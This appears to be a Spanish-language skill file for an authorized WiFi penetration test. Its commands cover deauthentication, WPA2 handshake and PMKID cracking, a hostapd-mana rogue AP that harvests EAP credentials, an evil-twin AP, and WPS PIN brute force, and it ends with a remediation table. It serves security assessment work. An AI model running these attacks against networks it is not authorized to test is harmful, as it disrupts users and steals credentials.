---
name: realizacion-de-prueba-de-penetracion-de-red-inalambrica
description: Ejecuta una prueba de penetración en redes inalámbricas para evaluar la seguridad WiFi mediante
  la captura de handshakes, el descifrado de claves WPA2/WPA3, la detección de puntos de acceso no autorizados (rogue AP) y
  la prueba de segmentación inalámbrica con Aircrack-ng y herramientas relacionadas.
domain: cybersecurity
subdomain: penetration-testing
tags:
- pentesting-inalambrico
- WiFi
- Aircrack-ng
- WPA2
- WPA3
- rogue-AP
- evil-twin
- 802.11
- Kismet
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1591
---

# Realización de prueba de penetración en red inalámbrica

## Descripción general

Las pruebas de penetración inalámbricas evalúan la seguridad de la infraestructura WiFi de una organización, incluyendo la fortaleza del cifrado, los mecanismos de autenticación, la detección de puntos de acceso no autorizados, el aislamiento de clientes y la segmentación de red. Las pruebas abarcan los protocolos 802.11a/b/g/n/ac/ax, WPA2-PSK, WPA2-Enterprise, WPA3-SAE, portales cautivos y Bluetooth/BLE cuando estén dentro del alcance.


## Cuándo usar

- Al realizar evaluaciones de seguridad que involucren pruebas de penetración en redes inalámbricas
- Al seguir procedimientos de respuesta ante incidentes para eventos de seguridad relacionados
- Al ejecutar pruebas de seguridad o auditorías programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos previos

- Autorización por escrito que especifique el alcance inalámbrico (SSIDs, BSSIDs, ubicaciones físicas)
- Adaptador inalámbrico compatible con modo monitor e inyección de paquetes (por ejemplo, Alfa AWUS036ACH, TP-Link TL-WN722N v1)
- Kali Linux con la suite Aircrack-ng, Bettercap, Wifite y Kismet
- Proximidad física a las redes inalámbricas objetivo
- Receptor GPS para mapeo (opcional)

## Fase 1 — Reconocimiento inalámbrico

### Habilitar el modo monitor

```bash
# Check wireless interfaces
iwconfig
airmon-ng

# Kill interfering processes
airmon-ng check kill

# Enable monitor mode
airmon-ng start wlan0
# Interface becomes wlan0mon

# Verify monitor mode
iwconfig wlan0mon
```

### Escaneo pasivo

```bash
# Discover all networks in range
airodump-ng wlan0mon -w wireless_scan --output-format csv,pcap

# Filter by specific channel
airodump-ng wlan0mon -c 6 -w channel6_scan

# Scan 5GHz band
airodump-ng wlan0mon --band a -w 5ghz_scan

# Scan all bands
airodump-ng wlan0mon --band abg -w full_scan

# Kismet passive scanning (advanced)
kismet -c wlan0mon
# Access web UI at http://localhost:2501
```

### Inventario de redes

| SSID | BSSID | Canal | Cifrado | Clientes | Señal |
|------|-------|-------|---------|----------|-------|
| CorpWiFi | AA:BB:CC:DD:EE:01 | 6 | WPA2-Enterprise | 45 | -55dBm |
| CorpGuest | AA:BB:CC:DD:EE:02 | 11 | WPA2-PSK | 12 | -60dBm |
| PrinterNet | AA:BB:CC:DD:EE:03 | 1 | WEP | 3 | -70dBm |
| HiddenSSID | AA:BB:CC:DD:EE:04 | 36 | WPA2-PSK | 8 | -65dBm |

## Fase 2 — Ataque WPA2-PSK

### Capturar el handshake de 4 vías

```bash
# Target specific network
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:02 -w corpguest wlan0mon

# Deauthenticate a client to force reconnection (handshake capture)
aireplay-ng -0 5 -a AA:BB:CC:DD:EE:02 -c FF:FF:FF:FF:FF:FF wlan0mon

# Verify handshake captured
aircrack-ng corpguest-01.cap
# Look for "1 handshake" in output
```

### Descifrar la clave WPA2

```bash
# Dictionary attack with Aircrack-ng
aircrack-ng -w /usr/share/wordlists/rockyou.txt corpguest-01.cap

# GPU-accelerated cracking with Hashcat
# Convert cap to hccapx format
hcxpcapngtool -o hash.hc22000 corpguest-01.cap

# Hashcat mode 22000 (WPA-PBKDF2-PMKID+EAPOL)
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule

# PMKID attack (no client needed)
hcxdumptool -i wlan0mon --enable_status=1 -o pmkid_dump.pcapng \
  --filterlist_ap=AA:BB:CC:DD:EE:02 --filtermode=2
hcxpcapngtool -o pmkid_hash.hc22000 pmkid_dump.pcapng
hashcat -m 22000 pmkid_hash.hc22000 /usr/share/wordlists/rockyou.txt
```

## Fase 3 — Ataque WPA2-Enterprise

```bash
# Set up rogue AP with EAP credential harvesting
# Using hostapd-mana
cat > hostapd-mana.conf << 'EOF'
interface=wlan0mon
ssid=CorpWiFi
hw_mode=g
channel=6
auth_algs=3
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP TKIP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=hostapd.eap_user
mana_wpe=1
mana_credout=creds.txt
EOF

# EAP user file
cat > hostapd.eap_user << 'EOF'
*   PEAP,TTLS,TLS,FAST
"t" TTLS-PAP,TTLS-CHAP,TTLS-MSCHAPV2,MSCHAPV2,MD5,GTC,TTLS,TTLS-MSCHAP "t" [2]
EOF

hostapd-mana hostapd-mana.conf

# Captured MSCHAP challenges can be cracked
# Crack NetNTLMv1 from EAP-MSCHAP
hashcat -m 5500 creds.txt /usr/share/wordlists/rockyou.txt
```

## Fase 4 — Ataque Evil Twin

```bash
# Create evil twin with Bettercap
sudo bettercap -iface wlan0mon

# Within Bettercap:
wifi.recon on
wifi.ap

# Or manual evil twin with hostapd + dnsmasq
cat > evil_twin.conf << 'EOF'
interface=wlan1
ssid=CorpGuest
hw_mode=g
channel=6
driver=nl80211
auth_algs=1
wpa=0
EOF

# Start captive portal
hostapd evil_twin.conf &
dnsmasq --no-daemon --interface=wlan1 --dhcp-range=192.168.1.10,192.168.1.100,12h \
  --address=/#/192.168.1.1

# Deauth clients from real AP to force connection to evil twin
aireplay-ng -0 0 -a AA:BB:CC:DD:EE:02 wlan0mon
```

## Fase 5 — Pruebas adicionales

### Detección de puntos de acceso no autorizados (Rogue AP)

```bash
# Compare authorized AP list against discovered APs
# Authorized BSSIDs from client documentation
# Flag any unknown BSSIDs broadcasting corporate SSIDs

# Check for misconfigured APs
# Personal hotspots bridging to corporate network
# IoT devices with default WiFi settings
```

### Prueba de aislamiento de clientes

```bash
# After connecting to guest network:
# Scan for other clients
nmap -sn 192.168.10.0/24

# Attempt to reach corporate resources
nmap -sT -p 80,443,445,3389 10.0.0.0/24

# Test VLAN hopping
# If guest network is not properly segmented from corporate
```

### Ataque WPS

```bash
# Check for WPS-enabled APs
wash -i wlan0mon

# WPS PIN bruteforce (if WPS enabled and not rate-limited)
reaver -i wlan0mon -b AA:BB:CC:DD:EE:03 -vv

# Pixie-Dust attack (offline WPS PIN recovery)
reaver -i wlan0mon -b AA:BB:CC:DD:EE:03 -K 1 -vv
```

## Plantilla de hallazgos

| Hallazgo | Severidad | CVSS | Remediación |
|----------|-----------|------|-------------|
| WPA2-PSK con frase de contraseña débil | Alta | 8.1 | Usar frase de contraseña de 20+ caracteres o migrar a WPA2-Enterprise |
| Cifrado WEP en red de impresoras | Crítica | 9.1 | Actualizar a WPA2/WPA3 y segmentar la VLAN de impresoras |
| WPS habilitado en AP de invitados | Media | 5.3 | Deshabilitar WPS en todos los puntos de acceso |
| Sin aislamiento de clientes en red de invitados | Alta | 7.5 | Habilitar aislamiento de AP y segmentación por VLAN |
| SSID corporativo emitido en rogue AP | Alta | 8.1 | Desplegar WIDS/WIPS e implementar 802.1X con validación de certificados |
| EAP-MSCHAP sin fijación de certificado | Alta | 7.5 | Exigir validación del certificado del servidor en todos los clientes |

## Referencias

- Documentación de Aircrack-ng: https://www.aircrack-ng.org/doku.php
- CISA Aircrack-ng: https://www.cisa.gov/resources-tools/services/aircrack-ng
- Especificación WPA3 de WiFi Alliance: https://www.wi-fi.org/discover-wi-fi/security
- NIST SP 800-153: Guidelines for Securing WLANs
- Modos WPA de Hashcat: https://hashcat.net/wiki/doku.php?id=example_hashes
